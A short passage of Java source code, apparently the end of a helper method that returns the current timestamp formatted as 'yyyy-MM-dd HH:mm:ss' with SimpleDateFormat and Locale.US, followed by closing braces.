        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
    }
}
